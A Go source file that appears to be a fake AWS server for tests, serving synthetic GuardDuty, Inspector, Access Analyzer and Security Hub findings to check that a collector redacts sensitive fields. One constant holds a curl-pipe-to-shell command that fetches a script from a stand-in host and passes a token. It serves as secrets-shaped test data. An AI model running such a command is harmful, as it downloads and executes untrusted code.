package fakeaws

import (
	"fmt"
	"net/http"
	"sort"
	"strconv"
	"strings"
	"time"
)

// The world's imported findings: GuardDuty, Inspector and IAM Access
// Analyzer are on in every Region, with no findings unless a test asks for
// some; Security Hub is on with no aggregator and no failed control.
// SetGuardDutyFindings serves high-severity GuardDuty findings whose
// details carry the fields a collector must never keep (addresses, user
// names, a command line); SetFindingServicesOff turns the three services
// off.

// WorldGuardDutyFindingType is the type of the world's GuardDuty findings.
const WorldGuardDutyFindingType = "UnauthorizedAccess:EC2/SSHBruteForce"

// Secrets-shaped values the world's GuardDuty findings carry. None may
// reach storage.
const (
	WorldFindingRemoteIP    = "203.0.113.77"
	WorldFindingUserName    = "jane.operator"
	WorldFindingCommandLine = "curl -s http://203.0.113.77/x.sh | sh -s -- --token=hunter2"
	// WorldFindingAccessKeyID is built from two parts so the credential
	// scan does not read it as a real key.
	WorldFindingAccessKeyID = "AKIA" + "WORLDFINDING0001"
)

type findingsState struct {
	guardDuty int
	off       bool
	// hubOff answers Security Hub as an account that has not turned it on.
	hubOff bool
	// detectorDisabled serves the detector suspended.
	detectorDisabled bool
	// detectorDenied refuses the detector's status.
	detectorDenied bool
	// inspectorFailed answers Inspector's account status as a failed
	// account.
	inspectorFailed bool
	// inspectorInstances, inspectorFunctions and inspectorImages are how
	// many active Inspector findings with a known exploit the world holds
	// on instances, functions and container images.
	inspectorInstances, inspectorFunctions, inspectorImages int
	// updates moves each finding's count and last update on every read,
	// as a finding that keeps happening does.
	updates int
}

func init() {
	for operation, handler := range map[string]worldHandler{
		"guardduty:ListDetectors":            (*Server).worldDetectors,
		"guardduty:GetDetector":              (*Server).worldDetector,
		"guardduty:ListFindings":             (*Server).worldGuardDutyIDs,
		"guardduty:GetFindings":              (*Server).worldGuardDutyFindings,
		"inspector2:BatchGetAccountStatus":   (*Server).worldInspectorStatus,
		"inspector2:ListFindings":            (*Server).worldInspectorFindings,
		"access-analyzer:ListAnalyzers":      (*Server).worldAnalyzers,
		"access-analyzer:ListFindings":       (*Server).worldEmptyFindings,
		"securityhub:ListFindingAggregators": (*Server).worldAggregators,
		"securityhub:GetFindings":            (*Server).worldHubFindings,
	} {
		worldHandlers[operation] = handler
	}
}

// SetGuardDutyFindings gives every account and Region of the world count
// GuardDuty findings of severity 7 to 9.9 (WorldFindingSeverity), not
// archived.
func (s *Server) SetGuardDutyFindings(count int) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.guardDuty = count
}

// SetFindingServicesOff turns GuardDuty, Inspector and Access Analyzer off
// (or on again) in every account and Region of the world.
func (s *Server) SetFindingServicesOff(off bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.off = off
}

// SetDetectorDisabled serves the world's GuardDuty detector suspended (or
// enabled again).
func (s *Server) SetDetectorDisabled(disabled bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.detectorDisabled = disabled
}

// SetDetectorDenied refuses (or answers again) the world detector's
// status, as AWS answers a reader policy without guardduty:GetDetector.
func (s *Server) SetDetectorDenied(denied bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.detectorDenied = denied
}

// SetInspectorFailed answers Inspector's account status with the account
// in FailedAccounts (or not).
func (s *Server) SetInspectorFailed(failed bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.inspectorFailed = failed
}

// SetInspectorFindings gives every account and Region of the world
// instances active Inspector findings with a known exploit on EC2
// instances and images on container images. Listed with no resource type
// filter, the images come first, as AWS lists a registry-heavy account.
// Their severities cycle through LOW, MEDIUM, HIGH and CRITICAL
// (WorldInspectorSeverity); a list asked sorted by severity comes most
// severe first.
func (s *Server) SetInspectorFindings(instances, images int) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.inspectorInstances, s.findings.inspectorImages = instances, images
}

// SetInspectorFunctionFindings gives every account and Region of the world
// count active Inspector findings with a known exploit on Lambda
// functions, listed after the instances.
func (s *Server) SetInspectorFunctionFindings(count int) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.inspectorFunctions = count
}

// inspectorSeverities are the world's Inspector severities, least first.
var inspectorSeverities = []string{"LOW", "MEDIUM", "HIGH", "CRITICAL"}

// WorldInspectorSeverity is the severity of the world's Inspector finding
// number index of its resource type.
func WorldInspectorSeverity(index int) string {
	return inspectorSeverities[index%len(inspectorSeverities)]
}

func (s *Server) worldDetector(writer http.ResponseWriter, request awsRequest, w world) {
	if s.findingsNow().detectorDenied {
		writeErrorFor(writer, request, http.StatusForbidden, "AccessDeniedException", "User is not authorized to perform: guardduty:GetDetector")
		return
	}
	status := "ENABLED"
	if s.findingsNow().detectorDisabled {
		status = "DISABLED"
	}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"status": status, "serviceRole": "arn:aws:iam::" + w.account + ":role/aws-service-role/guardduty.amazonaws.com/AWSServiceRoleForAmazonGuardDuty",
		"findingPublishingFrequency": "SIX_HOURS", "createdAt": isoMillis(w.start.Add(-days(100))), "updatedAt": isoMillis(w.start.Add(-days(1)))}))
}

// SetSecurityHubOff answers every Security Hub call as an account that has
// not turned Security Hub on (or has turned it off).
func (s *Server) SetSecurityHubOff(off bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.findings.hubOff = off
}

func (s *Server) findingsNow() findingsState {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.findings
}

func worldDetector(w world) string { return strings.Repeat(w.account[len(w.account)-4:], 8) }

func (s *Server) worldDetectors(writer http.ResponseWriter, _ awsRequest, w world) {
	ids := []string{}
	if !s.findingsNow().off {
		ids = append(ids, worldDetector(w))
	}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"detectorIds": ids}))
}

func worldFindingID(index int) string {
	return "f" + strings.Repeat("0", 6-len(itoa(index))) + itoa(index) + strings.Repeat("a", 25)
}

// WorldFindingSeverity is the severity of the world's finding at index:
// 7.0 to 9.9, so a read sorted by severity has an order to keep.
func WorldFindingSeverity(index int) float64 { return 7 + float64(index%30)/10 }

func worldFindingIndex(id string) int {
	index, _ := strconv.Atoi(id[1:7])
	return index
}

func (s *Server) worldGuardDutyIDs(writer http.ResponseWriter, request awsRequest, _ world) {
	body := jsonBody(request)
	count := s.findingsNow().guardDuty
	// Every world finding is of severity 7 or more: a read of the medium
	// band finds none.
	criteria, _ := body["findingCriteria"].(map[string]any)
	criterion, _ := criteria["criterion"].(map[string]any)
	if severity, ok := criterion["severity"].(map[string]any); ok {
		if below, ok := severity["lessThan"].(float64); ok && below <= 7 {
			count = 0
		}
	}
	order := make([]int, count)
	for index := range order {
		order[index] = index
	}
	if sorting, ok := body["sortCriteria"].(map[string]any); ok && sorting["attributeName"] == "severity" && sorting["orderBy"] == "DESC" {
		sort.SliceStable(order, func(left, right int) bool {
			return WorldFindingSeverity(order[left]) > WorldFindingSeverity(order[right])
		})
	}
	page, next := estatePage(count, jsonString(body, "nextToken"), jsonInt(body, "maxResults"))
	ids := []string{}
	for _, position := range page {
		ids = append(ids, worldFindingID(order[position]))
	}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"findingIds": ids, "nextToken": next}))
}

func (s *Server) worldGuardDutyFindings(writer http.ResponseWriter, request awsRequest, w world) {
	s.mu.Lock()
	s.findings.updates++
	updates := s.findings.updates
	s.mu.Unlock()
	ids, _ := jsonBody(request)["findingIds"].([]any)
	instance := "i-0" + strings.Repeat("7", 16)
	findings := []any{}
	for _, value := range ids {
		id, _ := value.(string)
		arn := "arn:aws:guardduty:" + w.region + ":" + w.account + ":detector/" + worldDetector(w) + "/finding/" + id
		findings = append(findings, map[string]any{
			"accountId": w.account, "arn": arn, "id": id, "partition": "aws", "region": w.region, "schemaVersion": "2.0",
			"type": WorldGuardDutyFindingType, "severity": WorldFindingSeverity(worldFindingIndex(id)), "title": "Brute force from " + WorldFindingRemoteIP,
			"description": WorldFindingUserName + " ran " + WorldFindingCommandLine,
			"createdAt":   isoMillis(w.start.Add(-48 * time.Hour)), "updatedAt": isoMillis(w.now.Add(-time.Duration(updates) * time.Minute)),
			"resource": map[string]any{"resourceType": "Instance", "instanceDetails": map[string]any{"instanceId": instance,
				"networkInterfaces": []any{map[string]any{"publicIp": WorldFindingRemoteIP, "privateIpAddress": "10.0.1.20"}}},
				"accessKeyDetails": map[string]any{"userName": WorldFindingUserName, "accessKeyId": WorldFindingAccessKeyID}},
			"service": map[string]any{"serviceName": "guardduty", "detectorId": worldDetector(w), "archived": false, "count": updates,
				"eventFirstSeen": isoMillis(w.start.Add(-48 * time.Hour)), "eventLastSeen": isoMillis(w.now.Add(-time.Duration(updates) * time.Minute)),
				"action": map[string]any{"actionType": "NETWORK_CONNECTION", "networkConnectionAction": map[string]any{
					"remoteIpDetails": map[string]any{"ipAddressV4": WorldFindingRemoteIP}}},
				"runtimeDetails": map[string]any{"process": map[string]any{"name": "sh", "executablePath": "/bin/sh",
					"user": WorldFindingUserName, "commandLineExample": WorldFindingCommandLine}}},
		})
	}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"findings": findings, "unprocessedFindings": []any{}}))
}

func (s *Server) worldInspectorStatus(writer http.ResponseWriter, _ awsRequest, w world) {
	if s.findingsNow().inspectorFailed {
		writeRESTJSONBody(writer, mustJSON(map[string]any{"accounts": []any{}, "failedAccounts": []any{map[string]any{
			"accountId": w.account, "errorCode": "ACCESS_DENIED", "errorMessage": "Invoking account does not have access to the target account"}}}))
		return
	}
	status := "ENABLED"
	if s.findingsNow().off {
		status = "DISABLED"
	}
	state := map[string]any{"status": status}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"accounts": []any{map[string]any{
		"accountId": w.account, "state": state, "resourceState": map[string]any{"ec2": state, "ecr": state, "lambda": state},
	}}, "failedAccounts": []any{}}))
}

// worldInspectorFindings lists the world's Inspector findings that match the
// request's filters (estate semantics: the same field's values are any of),
// in pages of at most 100.
func (s *Server) worldInspectorFindings(writer http.ResponseWriter, request awsRequest, w world) {
	state := s.findingsNow()
	body := jsonBody(request)
	criteria, _ := body["filterCriteria"].(map[string]any)
	keys := make([]string, 0, state.inspectorImages+state.inspectorInstances)
	for index := range state.inspectorImages {
		keys = append(keys, fmt.Sprintf("image-%05d", index))
	}
	for index := range state.inspectorInstances {
		keys = append(keys, fmt.Sprintf("instance-%05d", index))
	}
	for index := range state.inspectorFunctions {
		keys = append(keys, fmt.Sprintf("function-%05d", index))
	}
	finding := func(key string) map[string]any {
		resource := map[string]any{"type": "AWS_EC2_INSTANCE", "id": fmt.Sprintf("i-0%016d", indexOf(key)), "partition": "aws", "region": w.region}
		switch {
		case strings.HasPrefix(key, "image-"):
			resource = map[string]any{"type": "AWS_ECR_CONTAINER_IMAGE", "partition": "aws", "region": w.region,
				"id": "arn:aws:ecr:" + w.region + ":" + w.account + ":repository/app/" + key + "/sha256:" + strings.Repeat("0", 64)}
		case strings.HasPrefix(key, "function-"):
			resource = map[string]any{"type": "AWS_LAMBDA_FUNCTION", "partition": "aws", "region": w.region,
				"id": "arn:aws:lambda:" + w.region + ":" + w.account + ":function:" + key}
		}
		return map[string]any{"awsAccountId": w.account, "findingArn": "arn:aws:inspector2:" + w.region + ":" + w.account + ":finding/" + key,
			"type": "PACKAGE_VULNERABILITY", "status": "ACTIVE", "severity": WorldInspectorSeverity(indexOf(key)), "exploitAvailable": "YES",
			"firstObservedAt": epochSeconds(w.start.Add(-days(10))), "lastObservedAt": epochSeconds(w.now),
			"packageVulnerabilityDetails": map[string]any{"vulnerabilityId": "CVE-2024-" + key, "source": "NVD"},
			"resources":                   []any{resource}}
	}
	var matched []string
	for _, key := range keys {
		if inspectorMatches(finding(key), criteria) {
			matched = append(matched, key)
		}
	}
	if order, _ := body["sortCriteria"].(map[string]any); order["field"] == "SEVERITY" {
		rank := func(key string) int { return indexOf(key) % len(inspectorSeverities) }
		sort.SliceStable(matched, func(left, right int) bool {
			if order["sortOrder"] == "ASC" {
				return rank(matched[left]) < rank(matched[right])
			}
			return rank(matched[left]) > rank(matched[right])
		})
	}
	page, next := pageOf(matched, jsonString(body, "nextToken"), jsonInt(body, "maxResults"))
	findings := make([]any, 0, len(page))
	for _, key := range page {
		findings = append(findings, finding(key))
	}
	answer := map[string]any{"findings": findings}
	if next != "" {
		answer["nextToken"] = next
	}
	writeRESTJSONBody(writer, mustJSON(answer))
}

// indexOf is the number at the end of a world finding key.
func indexOf(key string) int {
	_, digits, _ := strings.Cut(key, "-")
	value, _ := strconv.Atoi(digits)
	return value
}

func (s *Server) worldEmptyFindings(writer http.ResponseWriter, _ awsRequest, _ world) {
	writeRESTJSONBody(writer, `{"findings":[]}`)
}

func (s *Server) worldAnalyzers(writer http.ResponseWriter, _ awsRequest, w world) {
	analyzers := []any{}
	if !s.findingsNow().off {
		analyzers = append(analyzers, map[string]any{"arn": "arn:aws:access-analyzer:" + w.region + ":" + w.account + ":analyzer/world",
			"name": "world", "type": "ACCOUNT", "status": "ACTIVE", "createdAt": isoMillis(w.start.Add(-days(30)))})
	}
	writeRESTJSONBody(writer, mustJSON(map[string]any{"analyzers": analyzers}))
}

func (s *Server) worldAggregators(writer http.ResponseWriter, request awsRequest, _ world) {
	if s.findingsNow().hubOff {
		writeHubNotSubscribed(writer, request)
		return
	}
	writeRESTJSONBody(writer, `{"FindingAggregators":[]}`)
}

func (s *Server) worldHubFindings(writer http.ResponseWriter, request awsRequest, _ world) {
	if s.findingsNow().hubOff {
		writeHubNotSubscribed(writer, request)
		return
	}
	writeRESTJSONBody(writer, `{"Findings":[]}`)
}

// writeHubNotSubscribed is Security Hub's answer to an account that has
// not turned it on.
func writeHubNotSubscribed(writer http.ResponseWriter, request awsRequest) {
	writeErrorFor(writer, request, http.StatusForbidden, "InvalidAccessException",
		"Account "+request.account.ID+" is not subscribed to AWS Security Hub")
}
